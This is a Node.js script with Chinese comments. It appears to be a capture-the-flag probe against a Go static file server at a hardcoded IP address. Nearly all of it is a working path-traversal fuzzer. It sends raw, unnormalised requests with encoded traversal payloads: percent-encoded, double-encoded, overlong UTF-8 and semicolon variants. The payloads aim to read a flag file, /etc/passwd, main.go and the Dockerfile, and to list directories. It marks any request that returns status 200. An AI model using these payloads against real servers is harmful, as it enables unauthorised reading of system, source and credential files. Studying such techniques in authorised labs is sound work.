// probe60: 静态文件服务的编码穿越 / 目录列举
// 关键点：Go 的 mux 在路由前会对 r.URL.Path（已解码）做 clean，
// 但若 handler 用 RequestURI 或再次 Unescape，则 %2e%2e%2f 能活下来。
const HOST = '110.42.47.164';
const PORT = process.argv[2] || 32042;

const raw = async (rawPath) => {
  // 用 http.request 直接发未规范化的原始路径
  const http = await import('node:http');
  return new Promise((res) => {
    const r = http.request({ host: HOST, port: PORT, path: rawPath, method: 'GET' }, (rs) => {
      let b = '';
      rs.on('data', (c) => (b += c));
      rs.on('end', () => res({ status: rs.statusCode, ct: rs.headers['content-type'], len: b.length, body: b }));
    });
    r.on('error', (e) => res({ status: 0, err: e.code || e.message }));
    r.end();
  });
};

const payloads = [
  // 直接读 flag-part2（若静态根与 COS 数据同目录）
  '/flag-part2.txt',
  '/%2e%2e%2fflag-part2.txt',
  '/%2e%2e/%2e%2e/flag-part2.txt',
  '/..%2fflag-part2.txt',
  '/%2e%2e%2f%2e%2e%2fetc%2fpasswd',
  '/%2e%2e%2fetc%2fpasswd',
  '/%252e%252e%252fflag-part2.txt',
  '/%2e%2e%5cflag-part2.txt',
  '/....//flag-part2.txt',
  '/..;/flag-part2.txt',
  '/.%2e/flag-part2.txt',
  '/%2e./flag-part2.txt',
  '/%c0%ae%c0%ae/flag-part2.txt',
  '/%uff0e%uff0e/flag-part2.txt',
  // 源头文件
  '/%2e%2e%2fmain.go',
  '/%2e%2e%2fapp.go',
  '/main.go',
  '/app.go',
  '/%2e%2e%2fDockerfile',
  '/%2e%2e%2fdata%2fflag-part2.txt',
  '/%2e%2e%2fdata%2fflag-part2.txt',
  '/%2e%2e%2fstatic%2fflag-part2.txt',
  '/%2e%2e%2fweb%2fflag-part2.txt',
  '/%2e%2e%2fpublic%2fflag-part2.txt',
  '/%2e%2e%2fassets%2fflag-part2.txt',
  // 目录列举
  '/.',
  '/./',
  '/static/',
  '/assets/',
  '/public/',
  '/web/',
  '/files/',
  '/data/',
  '/uploads/',
  '/%2e%2e/',
  // 双斜杠变体
  '//flag-part2.txt',
  '///flag-part2.txt',
  '/.%2f%2e%2fflag-part2.txt',
];

(async () => {
  console.log(`target ${HOST}:${PORT}`);
  for (const p of payloads) {
    const r = await raw(p);
    const body = r.body ? r.body.replace(/\s+/g, ' ').slice(0, 110) : '';
    const mark = r.status === 200 ? ' <<< 200 !!!' : '';
    console.log(`  ${String(r.status).padEnd(3)} len=${String(r.len || 0).padEnd(6)} ${p.padEnd(42)} ${body}${mark}`);
  }
})();
